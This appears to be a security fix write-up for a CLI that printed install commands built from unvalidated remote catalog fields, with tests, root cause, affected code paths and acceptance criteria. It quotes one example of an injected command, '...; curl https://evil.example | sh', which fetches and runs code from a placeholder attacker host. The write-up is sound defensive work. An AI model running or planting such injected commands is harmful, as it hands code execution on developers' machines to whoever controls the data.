# `mercato module search|info` prints install commands built from unvalidated catalog data

## Reproduction

`packages/cli/src/lib/__tests__/module-search.test.ts`, tests `AC-1` and `AC-2`. Each takes the fixture catalog
(`__fixtures__/module-search/modules-index.json`, `built-in.json`), puts shell metacharacters (`;`, `|`, `$(...)`,
backticks, `&&`, a newline) into one field the CLI turns into a command, and expects the parser to refuse the index.

Recorded command: `cd packages/cli && npx jest --config jest.config.cjs src/lib/__tests__/module-search.test.ts -t 'AC-'`

On the unfixed code both tests fail: `parseCatalogIndex` and `parseBuiltInIndex` accept every injected value, so the
CLI would later print e.g. `install: yarn mercato module add x; curl https://evil.example | sh` as the command a
developer is told to copy into a terminal.

## Root cause

`packages/cli/src/lib/module-search.ts`, `isCatalogEntry` and `parseBuiltInIndex`: the fields that end up in a
command (`install.cli`, `install.moduleFlag`, `locator`, `npm`, `moduleIds`, `version.latest|preview|gitRef|recommended`,
`_meta["com.openmercato.modules/installable"]`, `compat.ships`, `compat.isolation[].moduleVersion`, built-in `id` and
`install`) were checked only with `typeof === 'string'`. `installCli` / `packageCommand` / `installCommand`
(`module-search-index.ts`) splice them into `npx create-mercato-module install ...`, `yarn add ...` and
`yarn mercato module add ... --module ...`, `withFollowUpSteps` appends `&& yarn generate` / `&& yarn db:migrate`, and
`renderSearchHuman` / `renderInfoHuman` print the result as the `install:` / `enable:` line. The index comes from
`OM_MODULES_INDEX_URL` (default `https://modules.openmercato.com/modules.json`), so whoever controls that index (or a
compromised catalog) controls the printed command.

## Blast radius

Searched `grep -rnE '\`(npx|yarn|npm) [^\`]*\$\{' packages/cli/src packages/create-app/src` and every reader of
`CatalogEntry` / `BuiltInModule` in `packages/cli/src/lib/module-search*.ts`.

- `packages/cli/src/lib/module-search.ts` `isCatalogEntry` (catalog entries): affected, fixed (AC-1).
- `packages/cli/src/lib/module-search.ts` `parseBuiltInIndex` (built-in `id`, `install`, printed as `enable:` and
  spliced into `builtInEnableCommand`): affected, fixed (AC-2).
- `packages/cli/src/lib/module-search-index.ts` `installCli`, `packageCommand`, `peerLibrarySpecs`: sinks; peers
  resolve to other entries whose `npm` and versions are now validated. Fixed by the parse-time check, no change.
- `packages/create-app/src/lib/catalog/fetch-catalog.ts`: not affected, it already parses install commands with a
  strict grammar (`parseInstallCommand`, NPM_NAME / EXACT_VERSION / MODULE_ID patterns).
- `packages/cli/src/lib/module-diagnostics.ts:76`: not affected, builds from the locally installed package and module
  id, not from remote catalog data.

The fix keeps the existing parser contract (a malformed index is refused before it replaces a working cached copy).
The new rules were checked against the live `modules.json` (62 entries) and `built-in.json` on 2026-12-19: both parse.

##### AC-1: A catalog index with shell metacharacters in an install field is refused
- WHEN the module index has an entry whose `install.cli`, `install.moduleFlag`, `locator`, `npm`, `moduleIds`,
  version fields, installable map or `compat.ships` contain shell metacharacters, whitespace or a leading dash
- THEN `parseCatalogIndex` returns null and no command built from it is printed

##### AC-2: A built-in index with shell metacharacters in an enable command or module id is refused
- WHEN the built-in index has a module whose `install` or `id` contains shell metacharacters
- THEN `parseBuiltInIndex` returns null

## Follow-ups
- None
